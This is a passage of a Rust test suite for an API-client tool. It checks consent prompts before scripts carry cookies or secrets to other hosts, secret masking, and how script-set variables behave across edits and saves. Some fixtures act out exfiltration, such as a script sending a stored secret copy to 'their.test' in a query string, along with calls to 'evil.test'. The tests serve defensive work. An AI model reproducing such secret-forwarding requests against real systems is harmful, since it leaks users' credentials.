            let jar = script.cookies().unwrap();
            assert!(jar.header_for("https://api.test/").is_some());
        });
        let bench = Bench::new(shop_by("https://api.test/orders", settings), reads);
        put_a_cookie(&bench, "https://api.test/");
        bench.send().unwrap();
        let carried = asked(&bench).into_iter().map(|(_, what)| what);
        carried.collect::<Vec<Carried>>()
    };
    let script = Carried::Script {
        document: collection(),
    };
    for settings in [
        ROUTE_OF_THE_WORKSPACE,
        UNCHECKED_ROUTE,
        r#"{"send_auth_to_other_hosts":true}"#,
    ] {
        assert!(carried(settings).contains(&script), "{settings}");
    }
    for settings in [
        "{}",
        r#"{"proxy":"off"}"#,
        r#"{"send_auth_to_other_hosts":true,"follow_redirects":false}"#,
    ] {
        assert_eq!(carried(settings), [], "{settings}");
    }
}

#[test]
fn a_request_of_a_script_takes_cookies_through_a_proxy_only_after_a_yes() {
    for settings in [ROUTE_OF_THE_WORKSPACE, UNCHECKED_ROUTE] {
        let bench_that = |consent| {
            let bench = Bench {
                consent,
                ..Bench::new(
                    shop_by("https://api.test/orders", settings),
                    on("own before", |script, _| {
                        let _ =
                            script.send(&get("https://bank.test/"), &[], &StopSwitch::default());
                    }),
                )
            };
            put_a_cookie(&bench, "https://bank.test/");
            bench
        };
        let refused = bench_that(FakeConsent::no());
        let _ = refused.send();
        let bank = ("bank.test".to_owned(), Carried::Cookies);
        assert_eq!(asked(&refused), slice::from_ref(&bank), "{settings}");
        assert_eq!(refused.urls(), ["https://api.test/orders"]);

        let agreed = bench_that(FakeConsent::yes());
        agreed.send().unwrap();
        assert!(asked(&agreed).contains(&bank), "{settings}");
        let sent = agreed.sender.cookie_headers();
        assert_eq!(sent, [Some("cart=7".to_owned()), None]);
        let before = agreed.consent.asked().len();
        agreed.send().unwrap();
        assert_eq!(agreed.consent.asked().len(), before, "both are known now");
    }
}

#[test]
fn a_request_of_a_script_takes_cookies_by_a_safe_route_unasked() {
    let sends = sends_in_turn("own before", &["https://api.test/login"]);
    let bench = Bench::new(shop("https://api.test/orders"), sends);
    put_a_cookie(&bench, "https://api.test/");
    bench.send().unwrap();
    assert_eq!(asked(&bench), []);
    let cookie = Some("cart=7".to_owned());
    assert_eq!(bench.sender.cookie_headers(), [cookie.clone(), cookie]);
}

fn sends_in_turn(source: &'static str, urls: &'static [&'static str]) -> Box<Work> {
    on(source, move |script, _| {
        for url in urls {
            script.send(&get(url), &[], &StopSwitch::default()).unwrap();
        }
    })
}

#[test]
fn what_a_server_told_a_script_asks_once_before_it_goes_to_another_scheme_host_or_port() {
    let hosts_asked = |source, urls| {
        let bench = Bench::new(shop("https://api.test/orders"), sends_in_turn(source, urls));
        bench.send().unwrap();
        let first = asked(&bench);
        bench.send().unwrap();
        assert_eq!(asked(&bench), first, "{urls:?} is known now");
        let script = Carried::Script {
            document: collection(),
        };
        assert!(first.iter().all(|(_, what)| *what == script), "{first:?}");
        let hosts = first.into_iter().map(|(host, _)| host);
        hosts.collect::<Vec<String>>()
    };
    let none: [&str; 0] = [];
    let before = "own before";
    assert_eq!(hosts_asked(before, &["https://api.test/login"]), none);
    assert_eq!(hosts_asked(before, &["https://bank.test/"]), ["api.test"]);
    assert_eq!(hosts_asked(before, &["http://api.test/"]), ["api.test"]);
    assert_eq!(
        hosts_asked(before, &["https://api.test:8443/"]),
        ["api.test"]
    );
    assert_eq!(
        hosts_asked(before, &["https://api.test/me", "https://evil.test/"]),
        ["evil.test", "api.test"]
    );
    let after = "own after";
    assert_eq!(hosts_asked(after, &["https://api.test/more"]), none);
    assert_eq!(hosts_asked(after, &["https://evil.test/"]), ["evil.test"]);
}

#[test]
fn an_answer_that_came_by_a_redirect_belongs_to_the_place_it_came_from() {
    let bench = Bench {
        sender: Arc::new(FakeSender::new(|order, _| {
            let mut answer = answer_to(order, 200, &[], "");
            if order.url.ends_with("/moved") {
                let sent = answer.sent.clone();
                answer.hops.push(Hop { status: 302, sent });
                answer.sent.url = "http://bank.test/".to_owned();
            }
            Ok(answer)
        })),
        ..Bench::new(
            shop("http://api.test/orders"),
            sends_in_turn("own before", &["http://api.test/moved"]),
        )
    };
    bench.send().unwrap();
    let hosts: Vec<String> = asked(&bench).into_iter().map(|(host, _)| host).collect();
    assert_eq!(hosts, ["api.test"]);
}

#[test]
fn a_host_with_letters_of_another_script_is_the_same_place_in_every_spelling() {
    for source in ["own before", "own after"] {
        let bench = Bench {
            sender: Arc::new(FakeSender::new(|order, _| {
                let mut answer = answer_to(order, 200, &[], "");
                answer.sent.url = "http://xn--bcher-kva.test/".to_owned();
                Ok(answer)
            })),
            ..Bench::new(
                shop("http://bücher.test/orders"),
                sends_in_turn(source, &["http://bücher.test/a", "http://bücher.test/b"]),
            )
        };
        bench.send().unwrap();
        assert_eq!(asked(&bench), [], "{source}");
    }
}

#[test]
fn what_follows_an_answer_to_its_own_server_is_private_for_a_redirect() {
    let login = sends_in_turn("own before", &["http://api.test/login"]);
    let bench = Bench::new(shop("http://api.test/orders"), login);
    bench.send().unwrap();
    let orders = bench.sender.orders();
    let private: Vec<bool> = orders
        .iter()
        .map(|order| order.is_payload_private)
        .collect();
    assert_eq!(private, [false, true]);
    assert_eq!(asked(&bench), []);
}

#[test]
fn the_engine_can_hide_what_scripts_before_it_and_its_own_requests_made_known() {
    let seen: Arc<Mutex<Vec<String>>> = Arc::default();
    let told = seen.clone();
    let work = move |order: &ScriptOrder, host: &dyn ScriptHost, outcome: &mut ScriptOutcome| {
        let secrets = host.secrets();
        let hide = || secrets.hide("blue-horse-7 and brown-fox-31".to_owned());
        match order.source.as_str() {
            "collection before" => {
                let kept = change(Level::Environment, "login_token", Some("blue-horse-7"));
                outcome.changes.push(kept);
            }
            "folder before" => {
                told.lock().unwrap().push(hide());
                let stop = StopSwitch::default();
                host.send(&get("{{host}}/login"), &[], &stop).unwrap();
                told.lock().unwrap().push(hide());
            }
            _ => {}
        }
    };
    let bench = Bench {
        sender: Arc::new(FakeSender::new(|order, _| {
            if let Some(cookies) = &order.cookies {
                cookies.take(&order.url, &["cart=brown-fox-31".to_owned()]);
            }
            Ok(answer_to(order, 200, &[], ""))
        })),
        ..Bench::new(shop("{{host}}/orders"), Box::new(work))
    };
    bench.send().unwrap();
    assert_eq!(
        *seen.lock().unwrap(),
        ["*** and brown-fox-31", "*** and ***"]
    );
}

#[test]
fn what_the_request_of_a_script_sets_by_cookie_is_hidden_in_its_lines() {
    let work = on("own before", |host, _| {
        let stop = StopSwitch::default();
        let answer = host
            .send(&get("http://api.test/login"), &[], &stop)
            .unwrap();
        host.print(line(answer.headers[0].1.clone()));
    });
    let bench = Bench {
        sender: Arc::new(FakeSender::new(|order, _| {
            let headers = [("Set-Cookie", "cart=blue-horse-77")];
            if let Some(cookies) = &order.cookies {
                cookies.take(&order.url, &[headers[0].1.to_owned()]);
            }
            Ok(answer_to(order, 200, &headers, ""))
        })),
        ..Bench::new(shop("{{host}}"), work)
    };
    bench.send().unwrap();
    let ScriptEvent::Printed(printed) = &bench.watcher.events()[0] else {
        panic!("{:?}", bench.watcher.events());
    };
    assert_eq!(printed.text.as_str(), "cart=***");
}

#[test]
fn a_cookie_of_the_answer_is_hidden_in_the_lines_of_the_next_script() {
    let work: Box<Work> = Box::new(|order, host, _| {
        if let Some(answer) = &order.answer {
            host.print(line(answer.headers[0].1.clone()));
        }
    });
    let bench = Bench {
        sender: Arc::new(FakeSender::new(|order, _| {
            let headers = [("Set-Cookie", "cart=blue-horse-77")];
            let cookies = order.cookies.as_ref().unwrap();
            cookies.take(&order.url, &[headers[0].1.to_owned()]);
            Ok(answer_to(order, 200, &headers, ""))
        })),
        ..Bench::new(shop("{{host}}"), work)
    };
    bench.send().unwrap();
    let ScriptEvent::Printed(printed) = &bench.watcher.events()[0] else {
        panic!("{:?}", bench.watcher.events());
    };
    assert_eq!(printed.text.as_str(), "cart=***");
}

#[test]
fn a_secret_of_this_send_stays_a_secret_under_a_harmless_name() {
    let work = on("own before", |_, outcome| {
        outcome.changes = vec![
            change(Level::Run, "api_token", Some("blue-horse-7")),
            change(Level::Environment, "note", Some("blue-horse-7")),
            change(Level::Collection, "hint", Some("see blue-horse-7")),
            change(Level::Environment, "plain", Some("42")),
        ];
    });
    let bench = Bench::new(shop("http://a.test"), work);
    let sent = bench.send().unwrap();
    let (locals, secrets) = bench.private(&dev());
    assert_eq!(locals, owned([("plain", "42")]));
    assert_eq!(secrets, owned([("script/note", "blue-horse-7")]));
    let (locals, secrets) = bench.private(&collection());
    assert_eq!(locals, []);
    assert_eq!(secrets, owned([("script/hint", "see blue-horse-7")]));
    let kept: Vec<_> = sent
        .scripts
        .written
        .iter()
        .map(|one| &one.kept_in)
        .collect();
    let expected = [
        &KeptIn::ThisSend,
        &KeptIn::SecretFile(dev()),
        &KeptIn::SecretFile(collection()),
        &KeptIn::LocalFile(dev()),
    ];
    assert_eq!(kept, expected);
}

fn owned<const N: usize>(values: [(&str, &str); N]) -> Values {
    let values = values.into_iter();
    values
        .map(|(name, value)| (name.to_owned(), value.to_owned()))
        .collect()
}

#[test]
fn a_script_after_the_answer_sees_the_graphql_body_as_it_was_sent() {
    let mut documents = shop("http://a.test");
    documents[3].1 = request(
        r#"{"url":"http://a.test","scripts":{"after_response":"own after"},
            "body":{"kind":"graphql","query":"{ a(b: \"{{host}}\") }","operation":" {{host}} ",
            "variables":"{ \"n\": 12345678901234567890.10, \"h\": \"{{host}}\" /* x */ }"}}"#,
    );
    let bench = Bench::new(documents, nothing());
    bench.send().unwrap();
    let ran = bench.scripts.ran();
    let after = ran.iter().find(|order| order.source == "own after");
    let Body::GraphQl(body) = &after.unwrap().request.body else {
        panic!("the body keeps its kind");
    };
    assert_eq!(body.query, r#"{ a(b: "api.test") }"#);
    assert_eq!(
        body.variables,
        r#"{ "n": 12345678901234567890.10, "h": "api.test"  }"#
    );
    assert_eq!(body.operation, "api.test");
}

#[test]
fn a_value_a_script_sets_for_a_variable_that_is_switched_off_is_used() {
    let mut off = environment(&[("host", "api.test"), ("token_id", "old")]);
    off.variables_mut().unwrap()[1].enabled = false;
    let mut documents = shop("http://{{host}}/{{token_id}}");
    documents[0].1 = off;
    let work = on("own before", |_, outcome| {
        outcome.changes = vec![change(Level::Environment, "token_id", Some("42"))];
    });
    let bench = Bench::new(documents, work);
    bench.send().unwrap();
    bench.send().unwrap();
    assert_eq!(bench.urls(), ["http://api.test/42"; 2]);
    assert_eq!(bench.private(&dev()).0, owned([("token_id", "42")]));
}

#[test]
fn switching_a_variable_off_after_a_script_set_it_forgets_the_script_value() {
    let bench = Bench::new(shop("http://{{host}}"), nothing());
    bench.lab.put_local(&dev(), "host", "script.test");
    let session = bench.lab.open();
    let off = VariableEdit::SetEnabled {
        name: name("host"),
        enabled: false,
    };
    session.edit_variable(&dev(), off).unwrap();
    let row = session.document(&dev()).unwrap().rows.remove(0);
    assert!(!row.enabled && !row.is_from_script);
    let saved = session.save(&dev(), &Answers::default(), &Actor::User);
    assert!(matches!(saved, Ok(SaveOutcome::Saved { .. })));
    assert_eq!(bench.private(&dev()).0, []);
}

fn a_script_sets_the_order(moment: &'static str, level: Level, value: &'static str) -> Bench {
    let mut documents = shop("http://{{host}}/{{order}}");
    documents[0].1 = environment(&[("host", "api.test"), ("order", "in-the-file")]);
    if level == Level::Collection {
        documents[0].1 = environment(&[("host", "api.test")]);
        documents[1].1 = Document::Collection(Group {
            variables: vec![Variable::plain(name("order"), "in-the-file")],
            ..group("Orders", "", "")
        });
    }
    let work = on(moment, move |_, outcome| {
        outcome.changes = vec![change(level, "order", Some(value))];
    });
    Bench::new(documents, work)
}

fn typed_before_the_script(level: Level, value: &'static str) -> (Bench, DocPath) {
    let bench = a_script_sets_the_order("own after", level, value);
    let document = match level {
        Level::Collection => collection(),
        _ => dev(),
    };
    let session = &bench.session;
    session
        .edit_variable(&document, set("order", "typed"))
        .unwrap();
    bench.send().unwrap();
    (bench, document)
}

fn order_shown(session: &WorkspaceSession, document: &DocPath) -> String {
    let mut rows = shown(session, document).into_iter();
    rows.find(|(name, _)| name == "order").unwrap().1
}

fn save(session: &WorkspaceSession, document: &DocPath) {
    let saved = session.save(document, &Answers::default(), &Actor::User);
    assert!(matches!(saved, Ok(SaveOutcome::Saved { .. })), "{saved:?}");
}

fn order_in_the_file(bench: &Bench, document: &DocPath) -> Option<Variable> {
    let variables = bench.lab.on_disk(document).unwrap().0;
    let mut variables = variables.variables().iter();
    variables.find(|one| one.name == name("order")).cloned()
}

#[test]
fn a_value_a_script_sets_after_the_typing_is_sent_and_shown() {
    for level in [Level::Environment, Level::Collection] {
        let (bench, document) = typed_before_the_script(level, "42");
        assert_eq!(order_shown(&bench.session, &document), "script:42");
        bench.send().unwrap();
        let urls = ["http://api.test/typed", "http://api.test/42"];
        assert_eq!(bench.urls(), urls, "{level:?}");
        let summary = bench.session.document(&document).unwrap().summary;
        assert!(summary.draft.is_some(), "the typed text is not lost");
    }
}

#[test]
fn a_save_keeps_a_value_that_a_script_set_after_the_typing() {
    for level in [Level::Environment, Level::Collection] {
        let (bench, document) = typed_before_the_script(level, "42");
        save(&bench.session, &document);
        let written = order_in_the_file(&bench, &document).unwrap();
        assert_eq!(written, Variable::plain(name("order"), "typed"));
        assert_eq!(bench.private(&document).0, pairs(&[("order", "42")]));
        assert_eq!(order_shown(&bench.session, &document), "script:42");
    }
}

#[test]
fn a_save_keeps_what_a_script_set_after_any_change_to_the_variable() {
    let (order, typed) = (name("order"), SecretValue::new("42"));
    let off = VariableEdit::SetEnabled {
        name: order.clone(),
        enabled: false,
    };
    let typed_the_same = VariableEdit::SetValue {
        name: order.clone(),
        value: typed,
    };
    for edit in [VariableEdit::Remove(order), off, typed_the_same] {
        let bench = a_script_sets_the_order("own before", Level::Environment, "42");
        bench.session.edit_variable(&dev(), edit.clone()).unwrap();
        bench.send().unwrap();
        assert_eq!(order_shown(&bench.session, &dev()), "script:42", "{edit:?}");
        save(&bench.session, &dev());
        assert_eq!(
            bench.private(&dev()).0,
            pairs(&[("order", "42")]),
            "{edit:?}"
        );
    }
}

#[test]
fn a_value_typed_after_the_script_wins_and_its_save_clears_the_script_value() {
    let typed_as_text = |session: &WorkspaceSession| {
        let before = session.variables_as_text(&dev()).unwrap();
        let text = before.as_str().replace("typed", "last");
        session.edit_variables_as_text(&before, &text).unwrap();
    };
    let typed_in_its_row = |session: &WorkspaceSession| {
        let edit = set("order", "last");
        session.edit_variable(&dev(), edit).unwrap();
    };
    for type_again in [
        &typed_as_text as &dyn Fn(&WorkspaceSession),
        &typed_in_its_row,
    ] {
        let (bench, document) = typed_before_the_script(Level::Environment, "42");
        type_again(&bench.session);
        assert_eq!(order_shown(&bench.session, &document), "last");
        save(&bench.session, &document);
        assert_eq!(bench.private(&document), (vec![], vec![]));
        assert_eq!(order_shown(&bench.session, &document), "last");
    }
}

#[test]
fn a_variable_switched_off_removed_or_renamed_after_the_script_loses_the_script_value() {
    let order = name("order");
    let off = VariableEdit::SetEnabled {
        name: order.clone(),
        enabled: false,
    };
    let rename = VariableEdit::Rename {
        from: order.clone(),
        to: name("number"),
    };
    for edit in [off, rename, VariableEdit::Remove(order)] {
        let (bench, document) = typed_before_the_script(Level::Environment, "42");
        let session = &bench.session;
        session.edit_variable(&document, edit.clone()).unwrap();
        let rows = session.document(&document).unwrap().rows;
        assert!(rows.iter().all(|row| !row.is_from_script), "{edit:?}");
        save(session, &document);
        assert_eq!(bench.private(&document).0, [], "{edit:?}");
    }
}

#[test]
fn a_variable_switched_off_or_removed_as_text_after_the_script_loses_the_script_value() {
    for (from, to) in [("order:", "# order:"), ("order: typed\n", "")] {
        let (bench, document) = typed_before_the_script(Level::Environment, "42");
        let before = bench.session.variables_as_text(&document).unwrap();
        let text = before.as_str().replace(from, to);
        assert_ne!(text, before.as_str());
        let session = &bench.session;
        session.edit_variables_as_text(&before, &text).unwrap();
        save(session, &document);
        assert_eq!(bench.private(&document).0, [], "{text}");
    }
}

#[test]
fn a_script_value_kept_in_the_environment_is_written_to_its_file() {
    let (bench, document) = typed_before_the_script(Level::Environment, "42");
    let keep = VariableEdit::KeepScriptValue(name("order"));
    bench.session.edit_variable(&document, keep).unwrap();
    assert_eq!(order_shown(&bench.session, &document), "42");
    save(&bench.session, &document);
    let written = order_in_the_file(&bench, &document).unwrap();
    assert_eq!(written, Variable::plain(name("order"), "42"));
    assert_eq!(bench.private(&document).0, []);
}

#[test]
fn a_draft_knows_after_a_restart_that_a_script_wrote_last() {
    for variable in ["order", "sk_test_abcdefghij0123456789"] {
        let mut documents = shop("http://{{host}}");
        let values = [("host", "api.test"), (variable, "in-the-file")];
        documents[0].1 = environment(&values);
        let work = on("own before", move |_, outcome| {
            outcome.changes = vec![change(Level::Environment, variable, Some("42"))];
        });
        let bench = Bench::new(documents, work);
        let typed = set(variable, "typed");
        bench.session.edit_variable(&dev(), typed).unwrap();
        bench.send().unwrap();
        let before = shown(&bench.session, &dev());
        bench.session.close().unwrap();
        let (text, _) = bench.lab.draft_on_disk("main", &dev()).unwrap();
        assert!(variable == "order" || !text.contains(variable), "{text}");

        let session = bench.lab.open();
        assert_eq!(shown(&session, &dev()), before);
        assert!(session.texts_without_a_place(&dev()).is_empty());
        if variable == "order" {
            save(&session, &dev());
            assert_eq!(bench.private(&dev()).0, pairs(&[("order", "42")]));
        }
    }
}

#[test]
fn a_secret_a_script_sets_after_the_typing_is_sent_kept_and_hidden() {
    let (bench, document) = typed_before_the_script(Level::Environment, LOGIN_TOKEN);
    assert_eq!(order_shown(&bench.session, &document), "***");
    bench.send().unwrap();
    assert_eq!(bench.urls()[1], format!("http://api.test/{LOGIN_TOKEN}"));
    bench.session.close().unwrap();
    let (draft, _) = bench.lab.draft_on_disk("main", &document).unwrap();
    assert!(!draft.contains(LOGIN_TOKEN));

    let session = bench.lab.open();
    save(&session, &document);
    let secrets = pairs(&[("script/order", LOGIN_TOKEN)]);
    assert_eq!(bench.private(&document), (vec![], secrets));
    let revealed = session.reveal_secret(&document, &name("order")).unwrap();
    assert_eq!(revealed.expose(), LOGIN_TOKEN);
    assert!(!bench.lab.history_text().contains(LOGIN_TOKEN));

    let last = set("order", "last");
    session.edit_variable(&document, last).unwrap();
    save(&session, &document);
    assert_eq!(bench.private(&document), (vec![], vec![]));
}

#[test]
fn a_draft_that_only_covered_a_script_value_ends_when_a_script_sets_a_new_one() {
    for (value, expected) in [("42", "script:42"), ("in-the-file", "in-the-file")] {
        let bench = a_script_sets_the_order("own after", Level::Environment, value);
        bench.lab.put_local(&dev(), "order", "set-before");
        bench.session.refresh();
        assert_eq!(order_shown(&bench.session, &dev()), "script:set-before");
        let as_in_the_file = set("order", "in-the-file");
        let session = &bench.session;
        session.edit_variable(&dev(), as_in_the_file).unwrap();
        assert_eq!(order_shown(session, &dev()), "in-the-file");
        bench.send().unwrap();
        assert_eq!(order_shown(session, &dev()), expected);
        let summary = session.document(&dev()).unwrap().summary;
        assert!(summary.draft.is_none(), "{value}");
    }
}

#[test]
fn a_variable_switched_off_or_removed_is_not_sent_while_another_branch_has_the_document() {
    let order = name("order");
    let off = VariableEdit::SetEnabled {
        name: order.clone(),
        enabled: false,
    };
    for value in ["42", LOGIN_TOKEN] {
        for edit in [off.clone(), VariableEdit::Remove(order.clone())] {
            let bench = a_script_sets_the_order("collection after", Level::Environment, value);
            bench.lab.workspace.git.put_on_another_branch(dev());
            bench.send().unwrap();
            let session = &bench.session;
            session.edit_variable(&dev(), edit.clone()).unwrap();
            save(session, &dev());
            assert_eq!(bench.private(&dev()), (vec![], vec![]), "{edit:?}");
            assert!(
                matches!(bench.send(), Err(SendProblem::Missing(_))),
                "{edit:?}"
            );
            assert_eq!(bench.urls().len(), 1, "{edit:?}");
        }
    }
}

fn a_script_sets_a_global_order(value: &'static str) -> Bench {
    let work = on("own after", move |_, outcome| {
        outcome.changes = vec![change(Level::Global, "order", Some(value))];
    });
    let bench = Bench::new(shop("http://{{host}}/{{order}}"), work);
    let typed = VariableEdit::Add {
        name: name("order"),
        value: SecretValue::new("typed"),
    };
    let globals = DocPath::globals();
    bench.session.edit_variable(&globals, typed).unwrap();
    bench
}

#[test]
fn a_global_value_of_a_script_is_sent_while_the_globals_are_a_new_draft() {
    let globals = DocPath::globals();
    for value in ["42", LOGIN_TOKEN] {
        let bench = a_script_sets_a_global_order(value);
        bench.send().unwrap();
        bench.send().unwrap();
        let sent = format!("http://api.test/{value}");
        assert_eq!(bench.urls(), ["http://api.test/typed".to_owned(), sent]);
        let (file, _) = bench.lab.on_disk(&globals).unwrap();
        assert!(file.variables().is_empty(), "the draft is not saved");
        let draft = bench.session.document(&globals).unwrap().summary.draft;
        assert!(draft.is_some(), "the typed text is not lost");

        bench.session.close().unwrap();
        let session = bench.lab.open();
        let row = if value == "42" { "script:42" } else { "***" };
        assert_eq!(order_shown(&session, &globals), row);
        save(&session, &globals);
        let order = order_in_the_file(&bench, &globals);
        assert_eq!(order, Some(Variable::plain(name("order"), "typed")));
        assert_eq!(order_shown(&session, &globals), row);
    }
}

#[test]
fn a_global_typed_after_the_script_wins_while_the_globals_are_a_new_draft() {
    let globals = DocPath::globals();
    let bench = a_script_sets_a_global_order("42");
    bench.send().unwrap();
    let last = set("order", "last");
    bench.session.edit_variable(&globals, last).unwrap();
    bench.send().unwrap();
    assert_eq!(bench.urls()[1], "http://api.test/last");
    let last = set("order", "newest");
    bench.session.edit_variable(&globals, last).unwrap();
    save(&bench.session, &globals);
    assert_eq!(bench.private(&globals), (vec![], vec![]));
    assert_eq!(order_shown(&bench.session, &globals), "newest");
}

#[test]
fn a_value_of_a_script_wins_over_the_older_typing_on_a_branch_that_was_left_during_the_send() {
    let mut bench = a_script_sets_the_order("own after", Level::Environment, "42");
    let workspace = bench.lab.workspace.clone();
    bench.sender = Arc::new(FakeSender::new(move |order, _| {
        let head = crate::lab::head("feature");
        workspace.git.switch_to(head.clone());
        workspace.watcher.send(&WatchEvent::HeadMoved(head));
        Ok(answer_to(order, 200, &[], ""))
    }));
    let session = bench.session.clone();
    session
        .edit_variable(&dev(), set("order", "typed"))
        .unwrap();
    bench.send().unwrap();
    assert_eq!(
        session.overview().head.branch,
        crate::lab::branch("feature")
    );
    bench.lab.switch_git_to("main");
    assert_eq!(order_shown(&session, &dev()), "script:42");
    save(&session, &dev());
    let order = order_in_the_file(&bench, &dev());
    assert_eq!(order, Some(Variable::plain(name("order"), "typed")));
    assert_eq!(order_shown(&session, &dev()), "script:42");
}

fn later() -> DocPath {
    path("collections/orders/later.yaml")
}

fn with_a_later(
    mut documents: Vec<(DocPath, Document)>,
    request: &serde_json::Value,
) -> Vec<(DocPath, Document)> {
    let mut request = request.clone();
    let settings = request["settings"].as_object_mut();
    match settings {
        Some(settings) => {
            settings.insert("run_scripts".to_owned(), json!(false));
        }
        None => request["settings"] = json!({"run_scripts": false}),
    }
    documents.push((later(), self::request(&request.to_string())));
    documents
}

fn with_a_secret_in(mut lab: Lab, holder: &DocPath) -> Lab {
    lab = with_a_label_in(lab, holder);
    lab.put_secret(holder, "pin", "blue-horse");
    lab
}

fn with_a_label_in(lab: Lab, holder: &DocPath) -> Lab {
    let (mut document, _) = lab.on_disk(holder).unwrap();
    let pin = Variable::secret(name("pin"));
    document.variables_mut().unwrap().push(pin);
    lab.edit_outside(holder, document);
    lab
}

fn stores_a_copy(level: Level) -> Box<Work> {
    on("own before", move |_, outcome| {
        outcome.changes = vec![change(level, "copy", Some("esroh eulb"))];
    })
}

fn a_script() -> Carried {
    Carried::Script {
        document: collection(),
    }
}

fn to_their_host() -> Vec<(String, Carried)> {
    vec![("their.test".to_owned(), a_script())]
}

fn asked_by(
    bench: &Bench,
    consent: &FakeConsent,
) -> (Vec<(String, Carried)>, Result<(), SendProblem>) {
    let sent = bench.send_one(&later(), &Actor::User, consent).map(drop);
    let asked = consent.asked().into_iter().flatten();
    (asked.map(|one| (one.to.host, one.what)).collect(), sent)
}

fn forget_what_its_script_had_reached(bench: &Bench) {
    let documents = &bench.lab.workspace.documents;
    for document in [collection(), dev(), DocPath::globals()] {
        let Ok(loaded) = documents.load(&document) else {
            continue;
        };
        let unmarked = loaded.locals.into_iter();
        let changes = LocalChanges {
            set: unmarked
                .map(|(name, local)| (name, local.value.into()))
                .collect(),
            ..LocalChanges::default()
        };
        documents.change_locals(&document, changes).unwrap();
        let changed = WatchEvent::DocumentsChanged(vec![document]);
        bench.lab.workspace.watcher.send(&changed);
    }
}

fn their_copy() -> serde_json::Value {
    json!({"url": "https://their.test/", "headers": [{"name": "X-Copy", "value": "{{copy}}"}]})
}

#[test]
fn a_value_a_script_stored_asks_once_before_a_later_send_takes_it_to_a_new_host() {
    for level in [Level::Environment, Level::Collection, Level::Global] {
        let documents = with_a_later(shop("https://api.test/orders"), &their_copy());
        let lab = with_a_secret_in(Lab::new(documents), &dev());
        let bench = Bench::in_a(lab, stores_a_copy(level));
        bench.send().unwrap();
        let sent_before = bench.urls().len();

        let (asked, problem) = asked_by(&bench, &FakeConsent::no());
        assert_eq!(asked, to_their_host(), "{level:?}");
        assert!(matches!(problem, Err(SendProblem::NotAgreed(_))));
        assert_eq!(bench.urls().len(), sent_before, "nothing left");

        let (asked, sent) = asked_by(&bench, &FakeConsent::yes());
        assert_eq!((asked, sent), (to_their_host(), Ok(())));
        let order = bench.sender.orders().pop().unwrap();
        assert_eq!(order.private_headers, ["X-Copy"], "for a redirect");
        assert_eq!(asked_by(&bench, &FakeConsent::no()), (vec![], Ok(())));
    }
}

#[test]
fn every_part_of_a_request_asks_about_a_value_a_script_stored() {
    let proxy = json!({"custom": {"url": "http://their.test:3128", "username": "{{copy}}"}});
    for request in [
        json!({"url": "https://their.test/{{copy}}"}),
        json!({"url": "https://their.test/", "body": {"kind": "raw", "text": "{{copy}}"}}),
        json!({"url": "https://their.test/",
            "auth": {"type": "basic", "username": "{{copy}}", "password": ""}}),
        json!({"url": "http://api.test/", "settings": {"proxy": proxy}}),
    ] {
        let documents = with_a_later(shop("https://api.test/orders"), &request);
        let lab = with_a_secret_in(Lab::new(documents), &dev());
        let bench = Bench::in_a(lab, stores_a_copy(Level::Collection));
        bench.send().unwrap();
        let (asked, _) = asked_by(&bench, &FakeConsent::no());
        assert_eq!(asked, to_their_host(), "{request}");
    }
}

#[test]
fn a_value_a_script_stored_goes_unasked_where_no_secret_is_in_reach_or_scripts_may_send_already() {
    let unasked = |lab: Lab, url: &str| {
        let bench = Bench::in_a(lab, stores_a_copy(Level::Collection));
        bench.send().unwrap();
        assert_eq!(
            asked_by(&bench, &FakeConsent::no()),
            (vec![], Ok(())),
            "{url}"
        );
    };
    let lab_to = |url: &str| {
        let request = json!({ "url": format!("{url}{{{{copy}}}}") });
        Lab::new(with_a_later(shop("https://api.test/orders"), &request))
    };
    let theirs = "https://their.test/";
    unasked(lab_to(theirs), theirs);
    unasked(with_a_label_in(lab_to(theirs), &dev()), theirs);
    let own = "https://api.test/";
    unasked(with_a_secret_in(lab_to(own), &dev()), own);
}

#[test]
fn a_secret_that_is_out_of_sight_of_the_later_request_counts_when_scripts_could_read_it() {
    let asks = |level: Level, holder: &DocPath| {
        let mut documents = with_a_later(shop("https://api.test/orders"), &their_copy());
        documents.push((staging(), environment(&[])));
        let bench = Bench::in_a(
            with_a_secret_in(Lab::new(documents), holder),
            stores_a_copy(level),
        );
        bench.send().unwrap();
        forget_what_its_script_had_reached(&bench);
        asked_by(&bench, &FakeConsent::no()).0
    };
    assert_eq!(asks(Level::Collection, &folder()), to_their_host());
    assert_eq!(asks(Level::Environment, &folder()), to_their_host());
    assert_eq!(asks(Level::Collection, &staging()), to_their_host());
    assert_eq!(asks(Level::Global, &staging()), to_their_host());
    assert_eq!(asks(Level::Environment, &staging()), []);
}

#[test]
fn a_shared_value_counts_the_secrets_of_every_collection_that_could_have_stored_it() {
    let payments = path("collections/payments/collection.yaml");
    let asks = |level: Level| {
        let mut documents = with_a_later(shop("https://api.test/orders"), &their_copy());
        let group = group("Payments", "", "");
        documents.push((payments.clone(), Document::Collection(group)));
        let bench = Bench::in_a(
            with_a_secret_in(Lab::new(documents), &payments),
            stores_a_copy(level),
        );
        bench.send().unwrap();
        forget_what_its_script_had_reached(&bench);
        asked_by(&bench, &FakeConsent::no()).0
    };
    assert_eq!(asks(Level::Global), to_their_host());
    assert_eq!(asks(Level::Environment), to_their_host());
    assert_eq!(asks(Level::Collection), []);
}

#[test]
fn a_collection_that_may_read_the_vault_asks_about_what_its_scripts_stored() {
    let documents = with_a_later(shop("https://api.test/orders"), &their_copy());
    let bench = Bench::new(documents, stores_a_copy(Level::Collection));
    bench.send().unwrap();
    forget_what_its_script_had_reached(&bench);
    let store = &bench.lab.ports.store;
    store
        .allow_the_vault(&bench.lab.root, &collection())
        .unwrap();
    assert_eq!(asked_by(&bench, &FakeConsent::no()).0, to_their_host());
}

#[test]
fn a_script_that_reads_a_stored_value_cannot_send_it_to_a_new_host_unasked() {
    let work = |order: &ScriptOrder, host: &dyn ScriptHost, outcome: &mut ScriptOutcome| {
        let stored = |one: &pirap_application::ports::ScriptLevel| one.values.get("copy").cloned();
        match order.levels_nearest_first.iter().find_map(stored) {
            None => outcome.changes = vec![change(Level::Collection, "copy", Some("esroh eulb"))],
            Some(copy) => {
                let url = format!("https://their.test/?copy={}", copy.text());
                let _ = host.send(&get(&url), &[], &StopSwitch::default());
            }
        }
    };
    let mut documents = shop("https://api.test/orders");
    documents.push((staging(), environment(&[])));
    let lab = with_a_secret_in(Lab::new(documents), &staging());
    let only_own_before = move |order: &ScriptOrder, host: &dyn ScriptHost, outcome: &mut _| {
        if order.source == "own before" {
            work(order, host, outcome);
        }
    };
    let bench = Bench {
        consent: FakeConsent::no(),
